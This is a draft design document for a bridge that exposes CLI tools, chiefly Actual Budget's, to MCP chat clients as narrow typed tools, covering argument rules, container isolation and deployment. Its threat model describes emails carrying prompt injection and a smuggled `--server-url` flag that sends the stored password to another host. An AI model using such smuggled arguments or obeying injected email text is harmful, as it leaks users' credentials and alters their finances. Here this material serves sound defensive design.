# cli-mcp-bridge: design

Status: draft, 2026-12-31. Nothing here is built yet.

## Purpose

Expose command-line tools to MCP clients as a set of narrow, typed tools,
without giving the model a shell. The bridge runs in its own container, holds
the CLIs' credentials, and serves MCP over Streamable HTTP.

First use case: [GlyphStream](https://github.com/xiphux/glyphstream), a
self-hosted chat frontend, reads utility bill emails and updates the amount of
the matching recurring schedule in Actual Budget before the bill is paid.

### Goals

- Adding a CLI or an interaction is configuration, not development.
- One MCP tool per action, so a client's per-tool permissions are meaningful.
- The model supplies parameter values only, never the shape of a command.
- Works with any MCP client that supports Streamable HTTP.

### Non-goals

- A shell, a persistent workspace, or interactive (TTY) programs.
- CLIs that take a program as input (`python -c`, `ssh`, `find -exec`).
- Moving files in and out of the container.
- Approval prompts. Those belong to the MCP client.

## Architecture

```
GlyphStream ──MCP over HTTP, bearer token──▶ cli-mcp-bridge ──execFile──▶ actual ──▶ Actual server
```

TypeScript on Node, using the official MCP SDK. The server is stateless: every
call spawns one process and returns its output.

## Threat model

| Threat | Mitigation |
|---|---|
| Text the model reads (an email) tells it to misuse a tool | One tool per action, typed limits, and approval in the client |
| A parameter value is parsed as a flag | Argument rules 2 to 4 below |
| A CLI or one of its dependencies is malicious | Separate container, restricted network, only its own credentials |
| Another host calls the bridge | Bearer token required, no published port |
| Credentials leak through output | Known secret values are redacted from output and logs |

This is a tested risk, not a theoretical one. With `@actual-app/cli` 26.12.0,
`actual schedules list --server-url http://other-host` logs in to that host with
the password from `ACTUAL_PASSWORD`. A read-only command leaks the credential if
the model can add a flag.

**What remains:** the bridge can't tell whether an allowed value is *correct*. A
convincing fake bill can still propose a wrong amount within the limits, so
writes should require approval in the client.

## Configuration

TOML, read once at startup. Unknown keys and invalid definitions stop startup.
Secrets are referenced by environment variable name and never written here.

```toml
[server]
port = 8080
token_env = "BRIDGE_TOKEN"

[[cli]]
name = "actual"
command = "actual"
env_from = [
  "ACTUAL_SERVER_URL", "ACTUAL_SESSION_TOKEN", "ACTUAL_SYNC_ID", "ACTUAL_DATA_DIR",
]
timeout_seconds = 25
max_concurrent = 1

[[cli.tool]]
name = "schedules_list"
description = "List recurring schedules with their IDs, amounts and next dates. Amounts are integer cents; payments are negative."
args = ["schedules", "list"]
read_only = true

[[cli.tool]]
name = "schedule_set_amount"
description = "Set the amount of one recurring schedule. Changes nothing else about it."
args = [
  "schedules", "update",
  { flag = "--data", json = { amount = "{amount}" } },
  "--", "{id}",
]
params.id = { type = "string", pattern = "^[A-Za-z0-9-]+$", description = "Schedule ID from schedules_list" }
params.amount = { type = "integer", min = -50000, max = -1, description = "Integer cents, negative for a payment: $84.32 is -8432" }
```

Tools are advertised as `<cli>_<tool>`, for example `actual_schedules_list`.
GlyphStream adds its own `mcp__<server>__` prefix and truncates past 64
characters, so startup warns about long names.

`ACTUAL_SESSION_TOKEN` holds a budget-scoped API key, created in Actual under
Settings → General → Security → API keys, so the bridge never needs the server
password.

`schedule_set_amount` also works for a schedule in "approximately" mode. The
CLI's `amount` field replaces the number and leaves the matching mode alone.
Ranged amounts ("between") hold two numbers and are not supported by this tool.

### Parameters

- Types: `string`, `integer`, `number`, `boolean`.
- Limits: `enum`, `pattern`, `max_length`, `min`, `max`.
- A `{name}` placeholder in `args` is a required parameter.
- An optional parameter names its flag, and is left out when not supplied:
  `params.limit = { type = "integer", flag = "--limit" }`.
- `{ flag, json }` builds a JSON value from typed parameters. It is serialized,
  not assembled from text, so a value can't add extra fields.

### Argument rules

1. Use `execFile` with an argument array. Never a shell.
2. One array element is always exactly one argument, whatever the value holds.
3. Flags are passed as `--flag=value`, so a value can't be read as another flag.
4. String values used as bare arguments may not start with `-`. Definitions also
   put `--` before them where the CLI supports it.
5. Parameters that aren't in the definition are rejected, not ignored.
6. There is no free-form `args` parameter.

## Execution

- **Environment:** only `PATH`, `HOME` and the variables in `env_from`.
- **Working directory:** a fixed, empty, read-only directory. Some CLIs,
  including Actual's, search it for config files.
- **Timeout:** 25 s by default, below GlyphStream's 30 s, so the client gets a
  useful error. The whole process group is killed.
- **Unknown results:** a write that times out may still have happened. The error
  says so, and the bridge never retries.
- **Concurrency:** one process per CLI by default. Actual's CLI locks its local
  budget directory.
- **Output:** stdout is returned, with a size cap and a clear truncation note. A
  non-zero exit returns stderr as an MCP error.
- **Log:** time, tool, parameters, exit code and duration. Not output.

## HTTP

- The bridge won't start without a bearer token. Comparison is constant-time.
- `Origin` is checked, against DNS rebinding.
- `GET` returns 405, since there are no server-initiated messages.

## Discovery (second milestone)

`discover = true` reads `--help` recursively and generates definitions in the
same format as hand-written ones. Hand-written tools win on a name clash.

```toml
[[cli]]
name = "actual"
command = "actual"
discover = true
include = ["schedules *", "budgets month"]
exclude = ["schedules delete"]
deny_flags = ["--file"]
```

- Only options in a subcommand's own help become parameters. Global options
  appear only in the top-level help, so they are never exposed.
- Options whose placeholder is `<path>`, `<file>` or `<dir>` are dropped unless
  allowed. This is a heuristic; `deny_flags` is the reliable control.
- Commander help is supported first. Anything that can't be parsed is skipped
  with a warning, never exposed as a free-form tool.
- `--data <json>` has no visible schema, so config can override a discovered
  tool's description.
- A `print-config` command writes out the generated definitions for review.

**Startup cost:** one `actual --help` took 0.18 s. Actual has roughly 60
subcommands, so discovery is about 13 s in sequence (estimate). Run it in
parallel and cache it by CLI version, or generate it at image build time.

## Deployment

The published image contains no CLIs. Users extend it:

```dockerfile
FROM ghcr.io/xiphux/cli-mcp-bridge:1
RUN npm install -g @actual-app/cli@26.12.0
```

The bridge should reach one destination only: the service its CLI talks to. A
Docker network with `internal: true` blocks everything outside it, which is
enough when that service is a container on the same host.

When the service is on another machine, a small forwarder is the only way out:

```
MCP client ──▶ bridge ──▶ forwarder ──▶ Actual server (fixed IP and port)
 [ internal network "bridge" ]  [ network "egress" ]
```

```yaml
services:
  actual-bridge:
    build: .
    read_only: true
    cap_drop: [ALL]
    security_opt: ["no-new-privileges:true"]
    tmpfs: [/tmp]
    volumes:
      - ./bridge.toml:/config/bridge.toml:ro
      - actual-cache:/cache
    env_file: .env
    networks: [bridge]

  actual-forwarder:
    image: alpine/socat   # pin by digest
    command: TCP-LISTEN:5006,fork,reuseaddr TCP:${ACTUAL_IP}:${ACTUAL_PORT}
    networks:
      egress:
      bridge:
        aliases: ["${ACTUAL_HOSTNAME}"]

networks:
  bridge:
    internal: true
  egress:

volumes:
  actual-cache:
```

- The MCP client's container joins the `bridge` network as well as its own. The
  bridge joins no other network, since any other would give it a way out.
- The forwarder passes TCP through, so TLS still ends at Actual. With HTTPS, the
  alias must be the name on Actual's certificate, and `ACTUAL_SERVER_URL` uses
  that name with port 5006. The forwarder's target must be an IP address,
  because that name resolves to the forwarder itself inside Docker.
- Point it at Actual's own port where possible. Behind a shared reverse proxy,
  the bridge could also reach the proxy's other sites.
- Without HTTPS, the API key crosses the local network unencrypted.
- The bridge runs as an unprivileged user and publishes no port.
- CLIs in one bridge run as the same user, so one could read another's
  credentials. Run a separate bridge for each sensitive CLI.
- Keep the CLI version in step with the Actual server.

This network layout is untested. Milestone 1 must confirm that the bridge
reaches Actual and nothing else.

## Connecting GlyphStream

```toml
[[mcp_servers]]
id = "budget"
display_name = "Budget"
transport = "http"
url = "http://actual-bridge:8080/mcp"
auth = "per_user"
```

`per_user` matters. With `auth = "global"`, every GlyphStream user would be
offered the budget tools. With `per_user`, only someone who enters the bridge
token under Settings → MCP servers sees them.

### The utility bill task

A daily scheduled task with these tool settings:

| Tool | Setting |
|---|---|
| Email search and read | Allow |
| `actual_schedules_list` | Allow |
| `actual_schedule_set_amount` | Ask |
| Everything else | Off |

The prompt should tell it to:

1. Find recent bills from a named list of utility senders.
2. Match each bill to a schedule by name.
3. Continue only if the schedule's next date fits the bill's payment date.
4. Propose an update only if the amounts differ. This makes daily runs safe to
   repeat.
5. Report anything ambiguous instead of guessing.

## Milestones

1. **Hand-written tools.** Config, argument rules, execution, HTTP, image, and
   the two Actual tools. Done when a real bill updates a schedule on approval, and
   the network isolation has been tested.
2. **Discovery** for Commander CLIs, with `print-config`.
3. **More CLIs**, as needed: other help formats and example configs.

Tests for milestone 1 must cover values starting with `-`, values containing
spaces, quotes and newlines, undeclared parameters, the `--server-url` case
above, timeouts, and secret redaction.

## Open questions

1. How long does a real `schedules list` take against the server? The target is
   under 2 s.
2. Which permissions does Actual offer on an API key? Use the narrowest set that
   can list and update schedules.
